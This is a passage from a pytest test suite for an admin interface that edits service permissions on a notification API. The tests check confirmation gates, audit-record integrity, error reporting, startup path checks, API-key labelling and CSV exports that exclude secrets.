            acks = probe.all_starting_with("checkbox", "I confirm removing 'sms'")
            assert len(acks) == 1
            dialog.challenge_input.value = "VEText"
            acks[0].value = True
            assert _submit_is_enabled(dialog.submit_button), "both halves satisfied should enable submit"

            # Leave CRITICAL. Both halves must be torn down, not merely hidden.
            sms.value = True
            assert dialog.challenge_input.value == ""
            assert probe.all_starting_with("checkbox", "I confirm removing 'sms'")[0].value is True, (
                "the stale widget may survive; what must not survive is its being consulted"
            )

            # Re-enter CRITICAL. A fresh, unticked acknowledgement and a blank name.
            sms.value = False
            acks = probe.all_starting_with("checkbox", "I confirm removing 'sms'")
            assert len(acks) == 2, "re-entering CRITICAL must build a new acknowledgement box"
            assert not acks[1].value
            assert dialog.challenge_input.value == ""
            assert not _submit_is_enabled(dialog.submit_button), "the gate must be re-armed"

            await dialog.submit()

        assert "Complete the confirmation before continuing" in _notify_texts(probe.notify)
        dialog.final_dialog.open.assert_not_called()
        api.update_service_permissions.assert_not_awaited()


@pytest.mark.asyncio
async def test_dialogs_close_only_after_the_last_await(initialized_db, mock_config):
    """Nothing may await between the dialog closes and the end of the handler.

    close() only pushes a prop update; the Quasar "hide" it provokes round-trips back over
    the websocket as a separate event. It therefore cannot interleave into the synchronous
    run of the handler, but it is free to land during any subsequent await -- clearing
    permission_context while later lines still read it. That window is closed by ordering
    rather than reasoned about, so the ordering is what this pins.

    The race itself is not reproducible here (no websocket, and refresh_if_needed is a
    mock), which is precisely why the structural assertion is worth having.
    """
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [
            _service_body(["email"]),
            _service_body(["email"]),
            _service_body(["email", "sms"]),
        ]
        order: list = []
        async for dialog in _build_permissions_dialog(probe, api=api):
            dialog.perms_dialog.close.side_effect = lambda: order.append("perms_dialog.close")
            dialog.final_dialog.close.side_effect = lambda: order.append("final_dialog.close")
            dialog.cache_write.side_effect = lambda **k: order.append("cache_write")
            with patch(
                "app.ui.pages.services.refresh_if_needed",
                new_callable=AsyncMock,
                side_effect=lambda *a, **k: order.append("refresh_if_needed"),
            ):
                await dialog.open_dialog()
                probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
                await dialog.submit()

        assert order == ["cache_write", "refresh_if_needed", "final_dialog.close", "perms_dialog.close"]


@pytest.mark.asyncio
async def test_dismissing_the_dialog_mid_request_does_not_gut_the_audit_record(initialized_db, mock_config):
    """ESC during a slow POST must not blank the audit record's attribution.

    Quasar emits "hide" on ESC and on a backdrop click. That arrives as its own websocket
    message, so it runs clear_permission_state() while apply_permission_change is
    suspended on an await. Re-reading permission_context after that await produced an
    audit record with a blank environment, service_id and service_name and protected
    false -- and rewrite_json_artifact ATOMICALLY REPLACES the good pre-flight record with
    the gutted one, so the rollback array survives but no longer says which service in
    which environment it belongs to.
    """
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [
            _service_body(["email"]),
            _service_body(["email"]),
            _service_body(["email", "sms"]),
        ]
        async for dialog in _build_permissions_dialog(probe, api=api, protected=True):
            await dialog.open_dialog()

            async def dismiss_then_succeed(*_a, **_k):
                # The operator presses ESC while the request is in flight.
                _handlers_for(dialog.perms_dialog, "hide")[0]()

            api.update_service_permissions.side_effect = dismiss_then_succeed

            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
            await dialog.submit()

        final = dialog.rewrite_audit.call_args.args[1]
        assert final["outcome"] == "success"
        assert final["environment"] == "development"
        assert final["service_id"] == "svc-1"
        assert final["service_name"] == "VEText"
        assert final["protected"] is True
        assert final["before"] == ["email"]


@pytest.mark.asyncio
async def test_a_lost_protected_flag_is_recorded_as_protected(initialized_db, mock_config):
    """protected is a safety predicate, so an absent value must read as production.

    bool(None) is False, which is the wrong direction: it records a production change as
    unprotected in the one artifact anyone would use to reconstruct what happened.
    """
    from app.ui.permission_helpers import build_audit_payload, diff_permissions

    context: dict = {}
    payload = build_audit_payload(
        environment=context.get("environment", ""),
        service_id="svc-1",
        service_name="VEText",
        diff=diff_permissions(["email"], []),
        protected=bool(context.get("protected", True)),
        base_url="https://api.notifications.va.gov",
    )
    assert payload["protected"] is True


@pytest.mark.asyncio
async def test_a_failure_after_the_request_was_issued_is_reported_to_the_operator(initialized_db, mock_config):
    """finalize_permission_audit raising on the SUCCESS path must not be silent.

    NiceGUI hands an escaping exception to an app exception handler this application never
    registers, so a try/finally with no except leaves the operator with no green notify,
    no cache write and no dialog close -- and a re-submit that then aborts with "the
    service changed since this dialog was opened", which is true and misleading.
    """
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [
            _service_body(["email"]),
            _service_body(["email"]),
            _service_body(["email", "sms"]),
        ]
        with patch("app.ui.pages.services.logger") as log:
            async for dialog in _build_permissions_dialog(probe, api=api):
                await dialog.open_dialog()
                dialog.rewrite_audit.side_effect = OSError("[Errno 28] No space left on device")
                probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
                await dialog.submit()

        api.update_service_permissions.assert_awaited_once()
        texts = _notify_texts(probe.notify)
        assert any("may already have been applied" in t for t in texts), texts
        assert any("No space left on device" in t for t in texts), texts
        log.exception.assert_called_once()
        # The button is released regardless, so the operator is not stuck.
        assert dialog.submit_button.mock_calls[-1][0] == "enable"


@pytest.mark.asyncio
async def test_a_failure_before_anything_was_sent_says_so(initialized_db, mock_config):
    """build_api_client raises RuntimeError for an environment with no configured host."""
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.return_value = _service_body(["email"])
        with (
            patch("app.ui.pages.services.logger") as log,
            patch.object(page_services, "services_table", new_callable=AsyncMock) as table,
            patch("app.ui.pages.services.ensure_admin_auth", new_callable=AsyncMock, return_value=True),
            patch(
                "app.ui.pages.services.build_api_client",
                new_callable=AsyncMock,
                side_effect=[api, RuntimeError("Base URL missing for environment development")],
            ),
            patch("app.ui.pages.services.is_env_protected", new_callable=AsyncMock, return_value=False),
            patch("app.ui.pages.services.get_raw_base_url", new_callable=AsyncMock, return_value="https://x"),
            patch("app.ui.pages.services.write_permission_audit") as write_audit,
            patch("app.ui.pages.services.rewrite_json_artifact"),
            patch("app.ui.pages.services.update_service_permissions_cache", new_callable=AsyncMock),
        ):
            await page_services.services_page()
            table.call_args.args[1].update(
                {
                    "id": "svc-1",
                    "environment_value": "development",
                    "name": "VEText",
                    "_row_key": "svc-1|development",
                }
            )
            await table.call_args.args[3]()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
            await probe.widget_starting_with("button", "No changes").on_click.call_args.args[0]()

        texts = _notify_texts(probe.notify)
        assert any("failed before anything was sent" in t and "Base URL missing" in t for t in texts), texts
        write_audit.assert_not_called()
        log.exception.assert_called_once()


@pytest.mark.asyncio
async def test_the_resolved_base_url_is_shown_and_recorded(initialized_db, mock_config):
    """Classification is by environment NAME, but the name-to-URL binding is a DB row.

    An operator can point `dev` at https://api.notifications.va.gov from the Settings
    page. `dev` is on the non-production allowlist, so is_env_protected is False, the
    CRITICAL gate vanishes and the audit says protected: false -- the same fail-open the
    allowlist replaced, reached by a different route. Auto-escalating a listed environment
    that carries a URL override was rejected (pointing dev at a local instance is
    routine), so the mitigation is that the operator SEES where they are pointing, in both
    dialogs and in the record.
    """
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [
            _service_body(["email", "sms"]),
            _service_body(["email", "sms"]),
            _service_body(["email"]),
        ]
        async for dialog in _build_permissions_dialog(
            probe, api=api, protected=True, base_url="https://api.notifications.va.gov"
        ):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=False))

            inline = [w for w in probe.of_kind("label") if "VEText in development" in str(w.text)]
            assert inline, [str(w.text) for w in probe.of_kind("label")]
            assert "development -> https://api.notifications.va.gov" in inline[0].text

            dialog.challenge_input.value = "VEText"
            probe.widget_starting_with("checkbox", "I confirm removing 'sms'").value = True
            await dialog.submit()

            final = [w for w in probe.of_kind("label") if "VEText in development" in str(w.text)]
            assert all("https://api.notifications.va.gov" in w.text for w in final)
            assert len(final) == 2, "the final dialog must show the same host as the inline panel"

            await dialog.execute()

        assert dialog.write_audit.call_args.args[0]["base_url"] == "https://api.notifications.va.gov"
        assert dialog.rewrite_audit.call_args.args[1]["base_url"] == "https://api.notifications.va.gov"


def _status_error(status):
    return httpx.HTTPStatusError(
        "boom",
        request=httpx.Request("GET", "https://example.test/service/svc-1"),
        response=httpx.Response(status, json={"message": "nope"}),
    )


@pytest.mark.asyncio
async def test_permissions_dialog_reports_a_service_missing_its_environment(initialized_db, mock_config):
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        svc = {"id": "svc-1", "environment_value": None, "name": "VEText", "_row_key": "svc-1|"}
        async for dialog in _build_permissions_dialog(probe, api=api, service=svc):
            await dialog.open_dialog()
        assert "Selected service is missing required details" in _notify_texts(probe.notify)
        api.get_service.assert_not_called()


@pytest.mark.asyncio
async def test_permissions_dialog_bails_when_credentials_are_missing(initialized_db, mock_config):
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        with (
            patch.object(page_services, "services_table", new_callable=AsyncMock) as table,
            patch("app.ui.pages.services.ensure_admin_auth", new_callable=AsyncMock, return_value=False),
            patch("app.ui.pages.services.build_api_client", new_callable=AsyncMock, return_value=api),
        ):
            await page_services.services_page()
            table.call_args.args[1].update(
                {"id": "svc-1", "environment_value": "development", "name": "VEText", "_row_key": "k"}
            )
            await table.call_args.args[3]()
        api.get_service.assert_not_called()
        assert not probe.of_kind("dialog")[1].open.called


@pytest.mark.asyncio
async def test_apply_bails_when_credentials_disappear_between_open_and_submit(initialized_db, mock_config):
    """ensure_admin_auth is re-checked before the write, not trusted from dialog open."""
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.return_value = _service_body(["email"])
        with (
            patch.object(page_services, "services_table", new_callable=AsyncMock) as table,
            patch(
                "app.ui.pages.services.ensure_admin_auth",
                new_callable=AsyncMock,
                side_effect=[True, False],
            ),
            patch("app.ui.pages.services.build_api_client", new_callable=AsyncMock, return_value=api),
            patch("app.ui.pages.services.is_env_protected", new_callable=AsyncMock, return_value=False),
            patch("app.ui.pages.services.get_raw_base_url", new_callable=AsyncMock, return_value="https://x"),
            patch("app.ui.pages.services.write_permission_audit") as write_audit,
            patch("app.ui.pages.services.rewrite_json_artifact"),
            patch("app.ui.pages.services.update_service_permissions_cache", new_callable=AsyncMock),
        ):
            await page_services.services_page()
            table.call_args.args[1].update(
                {"id": "svc-1", "environment_value": "development", "name": "VEText", "_row_key": "k"}
            )
            await table.call_args.args[3]()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
            await probe.widget_starting_with("button", "No changes").on_click.call_args.args[0]()

        api.update_service_permissions.assert_not_awaited()
        write_audit.assert_not_called()


@pytest.mark.asyncio
async def test_open_read_401_hands_off_to_handle_unauthorized(initialized_db, mock_config):
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = _status_error(401)
        with patch("app.ui.pages.services.handle_unauthorized") as unauth:
            async for dialog in _build_permissions_dialog(probe, api=api):
                await dialog.open_dialog()
        unauth.assert_called_once()
        dialog.perms_dialog.open.assert_not_called()


@pytest.mark.asyncio
async def test_open_read_404_names_the_service_and_the_environment(initialized_db, mock_config):
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = _status_error(404)
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
        assert any("was not found in development" in t for t in _notify_texts(probe.notify))
        dialog.perms_dialog.open.assert_not_called()


@pytest.mark.asyncio
async def test_open_read_other_status_surfaces_the_api_message(initialized_db, mock_config):
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = _status_error(500)
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
        assert any("Failed to read service" in t for t in _notify_texts(probe.notify))


@pytest.mark.asyncio
async def test_open_read_transport_failure_is_named_as_such(initialized_db, mock_config):
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = httpx.ConnectError("no route to host")
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
        assert any("Could not reach the notification API" in t for t in _notify_texts(probe.notify))


@pytest.mark.asyncio
async def test_open_read_unexpected_failure_is_still_surfaced(initialized_db, mock_config):
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = ValueError("not json")
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
        assert any("Error reading service: not json" in t for t in _notify_texts(probe.notify))


@pytest.mark.asyncio
async def test_concurrency_reread_transport_failure_does_not_send(initialized_db, mock_config):
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [_service_body(["email"]), httpx.ConnectError("gone")]
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
            await dialog.submit()
        assert any("Could not re-read the service before updating" in t for t in _notify_texts(probe.notify))
        api.update_service_permissions.assert_not_awaited()
        dialog.write_audit.assert_not_called()


@pytest.mark.parametrize(
    "status,expected",
    [
        (403, "Not authorized to update this service"),
        (404, "not found in development"),
        (400, "Failed to update permissions"),
    ],
)
@pytest.mark.asyncio
async def test_update_status_errors_are_reported_and_audited(initialized_db, mock_config, status, expected):
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [_service_body(["email"]), _service_body(["email"])]
        api.update_service_permissions.side_effect = _status_error(status)
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
            await dialog.submit()
        assert any(expected in t for t in _notify_texts(probe.notify)), _notify_texts(probe.notify)
        final = dialog.rewrite_audit.call_args.args[1]
        assert final["outcome"] == "error"
        assert final["before"] == ["email"]
        dialog.cache_write.assert_not_awaited()


@pytest.mark.asyncio
async def test_update_401_hands_off_to_handle_unauthorized(initialized_db, mock_config):
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [_service_body(["email"]), _service_body(["email"])]
        api.update_service_permissions.side_effect = _status_error(401)
        with patch("app.ui.pages.services.handle_unauthorized") as unauth:
            async for dialog in _build_permissions_dialog(probe, api=api):
                await dialog.open_dialog()
                probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
                await dialog.submit()
        unauth.assert_called_once()
        assert dialog.rewrite_audit.call_args.args[1]["outcome"] == "error"


@pytest.mark.asyncio
async def test_update_transport_failure_is_audited_as_an_error(initialized_db, mock_config):
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [_service_body(["email"]), _service_body(["email"])]
        api.update_service_permissions.side_effect = httpx.ConnectError("gone")
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
            await dialog.submit()
        assert any("Could not reach the notification API" in t for t in _notify_texts(probe.notify))
        assert dialog.rewrite_audit.call_args.args[1]["outcome"] == "error"


@pytest.mark.asyncio
async def test_update_unexpected_failure_is_audited_as_an_error(initialized_db, mock_config):
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [_service_body(["email"]), _service_body(["email"])]
        api.update_service_permissions.side_effect = ValueError("not json")
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
            await dialog.submit()
        assert any("Error updating permissions: not json" in t for t in _notify_texts(probe.notify))
        assert dialog.rewrite_audit.call_args.args[1]["outcome"] == "error"


@pytest.mark.asyncio
async def test_verification_read_failure_tells_the_operator_to_re_read(initialized_db, mock_config):
    """The POST landed. Not knowing what it did is the dangerous state, so say so."""
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [
            _service_body(["email"]),
            _service_body(["email"]),
            httpx.ConnectError("gone"),
        ]
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
            await dialog.submit()
        texts = _notify_texts(probe.notify)
        assert any("verification read failed" in t for t in texts), texts
        final = dialog.rewrite_audit.call_args.args[1]
        assert final["outcome"] == "error"
        assert "verification read failed" in final["error"]
        dialog.cache_write.assert_not_awaited()


@pytest.mark.asyncio
async def test_a_protected_additive_change_is_red_but_needs_no_typed_challenge(initialized_db, mock_config):
    """T2: production, additive only. Red styling, itemized, but no challenge apparatus."""
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [
            _service_body(["email"]),
            _service_body(["email"]),
            _service_body(["email", "sms"]),
        ]
        async for dialog in _build_permissions_dialog(probe, api=api, protected=True):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
            assert dialog.submit_button.props.call_args.args[0] == "color=negative"
            assert not probe.all_starting_with("checkbox", "I confirm removing")
            await dialog.submit()
            dialog.final_dialog.open.assert_not_called()

        api.update_service_permissions.assert_awaited_once_with("svc-1", ["email", "sms"])
        assert dialog.write_audit.call_args.args[0]["protected"] is True


@pytest.mark.asyncio
async def test_a_stale_cache_row_is_reported_next_to_the_success(initialized_db, mock_config):
    """A green "verified" beside a table still showing the old set is a misread waiting."""
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [
            _service_body(["email"]),
            _service_body(["email"]),
            _service_body(["email", "sms"]),
        ]
        async for dialog in _build_permissions_dialog(probe, api=api):
            dialog.cache_write.return_value = False
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
            await dialog.submit()
        assert any("Run sync to refresh the table" in t for t in _notify_texts(probe.notify))


@pytest.mark.asyncio
async def test_a_nameless_service_says_why_the_challenge_cannot_be_completed(initialized_db, mock_config):
    """validate_typed_challenge correctly refuses a blank expected name.

    Left alone that renders as "Type the service name exactly: " with submit disabled
    forever and nothing for the operator to act on. Correct, and undiagnosable.
    """
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.return_value = {"id": "svc-1", "name": "", "permissions": ["email", "sms"]}
        svc = {"id": "svc-1", "environment_value": "development", "name": "", "_row_key": "k"}
        async for dialog in _build_permissions_dialog(probe, api=api, protected=True, service=svc):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=False))
            hints = [w for w in probe.of_kind("label") if "cannot be satisfied" in str(w.text)]
            assert hints, [str(w.text) for w in probe.of_kind("label")]
            assert not _submit_is_enabled(dialog.submit_button)
            await dialog.submit()
        api.update_service_permissions.assert_not_awaited()


class TestStartupWritabilityCheck:
    def test_required_paths_include_the_db_dir_artifacts_and_nicegui_storage(self, tmp_path):
        with (
            patch.object(_st.config, "database_path", str(tmp_path / "sub" / "app.db")),
            patch.dict(os.environ, {"NICEGUI_STORAGE_PATH": "/somewhere/.nicegui"}),
        ):
            paths = _st.required_writable_paths()

        assert str(tmp_path / "sub") in paths
        assert "data/permission_changes" in paths
        assert "data/template_copies" in paths
        assert "data/send_response" in paths
        assert "/somewhere/.nicegui" in paths

    def test_nicegui_storage_defaults_to_the_cwd_relative_directory(self):
        env = {k: v for k, v in os.environ.items() if k != "NICEGUI_STORAGE_PATH"}
        with patch.dict(os.environ, env, clear=True):
            assert ".nicegui" in _st.required_writable_paths()

    def test_passes_silently_when_everything_is_writable(self):
        with patch.object(_st, "describe_unwritable_paths", return_value=[]):
            _st.check_required_paths_writable()

    def test_raises_naming_every_bad_path_and_the_remediation(self):
        with patch.object(
            _st,
            "describe_unwritable_paths",
            return_value=["/app/data: cannot create files", "/app/.nicegui: cannot create files"],
        ):
            with pytest.raises(RuntimeError) as exc:
                _st.check_required_paths_writable()

        message = str(exc.value)
        assert "/app/data" in message
        assert "/app/.nicegui" in message
        # The remediation is the whole point -- both previous incidents were root-owned
        # bind mounts, and the fix is not guessable from a PermissionError.
        assert "chown" in message
        assert "APP_UID" in message

    @pytest.mark.asyncio
    async def test_startup_runs_the_check_before_touching_the_database(self):
        """Wiring test. Without it, deleting the call from startup() breaks nothing --
        verified by mutation: the check itself stayed green while the app lost it.
        Order matters too: create_all() is what fails cryptically on an unwritable dir.
        """
        calls = []
        with (
            patch.object(_st, "check_required_paths_writable", side_effect=lambda: calls.append("check")),
            patch.object(_st, "create_all", new=AsyncMock(side_effect=lambda: calls.append("create_all"))),
            patch.object(_st, "ensure_default_hosts", new=AsyncMock()),
            patch.object(_st, "migrate_plaintext_users_to_encrypted", new=AsyncMock()),
        ):
            await _st.startup()

        assert calls == ["check", "create_all"]

    @pytest.mark.asyncio
    async def test_startup_aborts_when_the_check_fails(self):
        with (
            patch.object(_st, "check_required_paths_writable", side_effect=RuntimeError("boom")),
            patch.object(_st, "create_all", new=AsyncMock()) as create_all,
        ):
            with pytest.raises(RuntimeError, match="boom"):
                await _st.startup()

        create_all.assert_not_awaited()


class TestBuildApiKeyMap:
    def test_builds_map(self):
        key1 = MagicMock()
        key1.id = "remote-1"
        key2 = MagicMock()
        key2.id = "remote-2"
        result = helpers.build_api_key_map([key1, key2])
        assert result == {"remote-1": key1, "remote-2": key2}

    def test_empty_list(self):
        assert helpers.build_api_key_map([]) == {}


class TestLocalKeyStatus:
    @staticmethod
    def _key(revoked=False, expiry_date=None):
        key = MagicMock()
        key.revoked = revoked
        key.expiry_date = expiry_date
        return key

    def test_unlinked_has_no_status(self):
        assert helpers.local_key_status(None) == ""

    def test_active(self):
        assert helpers.local_key_status(self._key()) == "Active"

    def test_revoked(self):
        assert helpers.local_key_status(self._key(revoked=True)) == "Revoked"

    def test_expired(self):
        assert helpers.local_key_status(self._key(expiry_date="2000-01-01T00:00:00")) == "Expired"

    def test_future_expiry_is_active(self):
        assert helpers.local_key_status(self._key(expiry_date="2999-01-01T00:00:00")) == "Active"

    def test_revoked_takes_precedence_over_expired(self):
        key = self._key(revoked=True, expiry_date="2000-01-01T00:00:00")
        assert helpers.local_key_status(key) == "Revoked"


class TestFormatLocalKeyLabel:
    def test_unlinked_is_bare_name(self):
        assert helpers.format_local_key_label("Key One", "") == "Key One"

    def test_active_is_bare_name(self):
        assert helpers.format_local_key_label("Key One", "Active") == "Key One"

    def test_revoked_is_flagged(self):
        assert helpers.format_local_key_label("Key One", "Revoked") == "Key One (revoked)"

    def test_expired_is_flagged(self):
        assert helpers.format_local_key_label("Key One", "Expired") == "Key One (expired)"


class TestLinkCreatedLocalKey:
    """The create-key API response contains only the secret, so the remote id has to
    be recovered by re-reading api_keys after the follow-up sync."""

    @pytest.mark.asyncio
    async def test_links_single_match(self):
        key = MagicMock()
        key.id = "remote-1"
        key.name = "Key One"
        key.created_at = "2026-01-01T00:00:00"
        linked = AsyncMock(return_value=True)

        with (
            patch.object(page_api_keys, "list_api_keys", AsyncMock(return_value=[key])),
            patch.object(page_api_keys, "link_local_key", linked),
        ):
            result = await page_api_keys._link_created_local_key(7, "svc-1", "dev", "Key One")

        assert result is True
        linked.assert_awaited_once_with(7, "remote-1")

    @pytest.mark.asyncio
    async def test_picks_newest_when_names_collide(self):
        older = MagicMock(id="remote-old", created_at="2026-01-01T00:00:00")
        older.name = "Key One"
        newer = MagicMock(id="remote-new", created_at="2026-06-01T00:00:00")
        newer.name = "Key One"
        linked = AsyncMock(return_value=True)

        with (
            patch.object(page_api_keys, "list_api_keys", AsyncMock(return_value=[older, newer])),
            patch.object(page_api_keys, "link_local_key", linked),
        ):
            await page_api_keys._link_created_local_key(7, "svc-1", "dev", "Key One")

        linked.assert_awaited_once_with(7, "remote-new")

    @pytest.mark.asyncio
    async def test_ignores_other_names(self):
        other = MagicMock(id="remote-1", created_at="2026-01-01T00:00:00")
        other.name = "Other Key"
        linked = AsyncMock()

        with (
            patch.object(page_api_keys, "list_api_keys", AsyncMock(return_value=[other])),
            patch.object(page_api_keys, "link_local_key", linked),
        ):
            result = await page_api_keys._link_created_local_key(7, "svc-1", "dev", "Key One")

        assert result is False
        linked.assert_not_awaited()

    @pytest.mark.asyncio
    async def test_no_match_returns_false(self):
        linked = AsyncMock()
        with (
            patch.object(page_api_keys, "list_api_keys", AsyncMock(return_value=[])),
            patch.object(page_api_keys, "link_local_key", linked),
        ):
            assert await page_api_keys._link_created_local_key(7, "svc-1", "dev", "Key One") is False
        linked.assert_not_awaited()

    @pytest.mark.asyncio
    async def test_lookup_failure_does_not_raise(self):
        """The secret is already stored by this point; a failed link must never
        propagate and lose it."""
        with patch.object(page_api_keys, "list_api_keys", AsyncMock(side_effect=RuntimeError("boom"))):
            assert await page_api_keys._link_created_local_key(7, "svc-1", "dev", "Key One") is False


class TestBuildLocalKeyOptions:
    @staticmethod
    def _local(row_id, name, api_key_id=None):
        local = MagicMock(id=row_id, api_key_id=api_key_id)
        local.key_name = name
        return local

    def test_unlinked_key_is_unannotated(self):
        options = helpers.build_local_key_options([self._local(1, "Key One")], {})
        assert options == {1: "Key One"}

    def test_linked_active_key_is_unannotated(self):
        remote = MagicMock(revoked=False, expiry_date=None)
        options = helpers.build_local_key_options([self._local(1, "Key One", "remote-1")], {"remote-1": remote})
        assert options == {1: "Key One"}

    def test_revoked_key_is_flagged(self):
        remote = MagicMock(revoked=True, expiry_date=None)
        options = helpers.build_local_key_options([self._local(1, "Key One", "remote-1")], {"remote-1": remote})
        assert options == {1: "Key One (revoked)"}

    def test_expired_key_is_flagged(self):
        remote = MagicMock(revoked=False, expiry_date="2000-01-01T00:00:00")
        options = helpers.build_local_key_options([self._local(1, "Key One", "remote-1")], {"remote-1": remote})
        assert options == {1: "Key One (expired)"}

    def test_linked_but_missing_remote_row_is_unannotated(self):
        # The api_keys cache may simply not have been synced; that is not evidence
        # the key is bad.
        options = helpers.build_local_key_options([self._local(1, "Key One", "remote-1")], {})
        assert options == {1: "Key One"}


# ===================================================================
# Page-level CSV export wiring: run each page, capture the export_rows builder
# passed to add_export_button, invoke it, and check the resulting CSV.
# ===================================================================


def _export_models():
    from app.models import (
        ApiKey,
        CommunicationItem,
        InboundNumber,
        ProviderDetail,
        Service,
        ServiceCallback,
        SmsSender,
        Template,
        User,
    )

    svc = Service(id="svc-1", environment="development", name="Alpha Service", permissions='["email"]')
    return {
        "service": svc,
        "api_key": ApiKey(
            id="key-1", environment="development", service_id="svc-1", name="Key One", created_by="user-1"
        ),
        "user": User(
            id="user-1",
            environment="development",
            name="Pat Example",
            email_address="pat@example.com",
            current_session_id="SESSION-SECRET",
            permissions={"svc-1": ["manage_settings"]},
        ),
        "comm_item": CommunicationItem(id="ci-1", environment="development", name="Appointments", va_profile_item_id=5),
        "inbound": InboundNumber(
            id="in-1",
            environment="development",
            number="+15555550100",
            service_id="svc-1",
            auth_parameter="AUTH-SECRET",
        ),
        "provider": ProviderDetail(id="p-1", environment="development", display_name="Twilio", created_by_name="Ops"),
        "callback": ServiceCallback(
            id="cb-1",
            environment="development",
            service_id="svc-1",
            url="https://cb.example",
            notification_statuses=["delivered"],
        ),
        "sms_sender": SmsSender(
            id="sms-1",
            environment="development",
            service_id="svc-1",
            sms_sender="12345",
            sms_sender_specifics={"k": "v"},
        ),
        "template": Template(
            id="t-1",
            environment="development",
            service_id="svc-1",
            name="Reminder",
            template_type="email",
            content="Line one\nLine two",
            communication_item_id="ci-1",
        ),
    }


async def _capture_page_export(mod_path, run_page, extra_patches=()):
    """Run a page with mocked UI and return the kwargs given to add_export_button."""
    from contextlib import ExitStack

    captured: dict = {}

    def capture(rows, columns, filename, **kwargs):
        captured.update(rows=rows, columns=columns, filename=filename, **kwargs)

    original = (_st.config, _st.state, _st.encryption)
    _st.state = SharedTestState(environment="development")
    try:
        with ExitStack() as stack:
            stack.enter_context(mock_page_ui(mod_path))
            stack.enter_context(patch(f"{mod_path}.add_export_button", side_effect=capture))
            for p in extra_patches:
                stack.enter_context(p)
            await run_page()
    finally:
        _st.config, _st.state, _st.encryption = original
    return captured


def _export_csv(captured):
    rows = captured["export_rows"]()
    assert len(rows) == len(captured["rows"]), "export_rows must stay parallel to table rows for sorting"
    return helpers.dicts_to_csv(rows)


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "mod_path,page_attr,patches,expected,forbidden,sensitive",
    [
        (
            "app.ui.pages.api_keys",
            "api_keys_page",
            {"list_api_keys": ["api_key"], "list_services": ["service"], "list_users": ["user"]},
            ["Created By Email", "pat@example.com", "Service Name", "Alpha Service", "Key One"],
            [],
            True,
        ),
        (
            "app.ui.pages.comm_items",
            "communication_items_page",
            {"list_communication_items": ["comm_item"]},
            ["VA Profile Item ID", "Appointments"],
            [],
            False,
        ),
        (
            "app.ui.pages.inbound_numbers",
            "inbound_numbers_page",
            {"list_inbound_numbers": ["inbound"], "list_services": ["service"]},
            ["Service Name", "Alpha Service", "+15555550100"],
            ["AUTH-SECRET", "Auth Parameter"],
            False,
        ),
        (
            "app.ui.pages.provider_details",
            "provider_details_page",
            {"list_provider_details": ["provider"]},
            ["Created By Name", "Ops", "Twilio"],
            [],
            True,
        ),
        (
            "app.ui.pages.service_callbacks",
            "service_callbacks_page",
            {"list_service_callbacks": ["callback"], "list_services": ["service"]},
            ["Service Name", "Alpha Service", "https://cb.example", '"[""delivered""]"'],
            [],
            False,
        ),
        (
            "app.ui.pages.sms_senders",
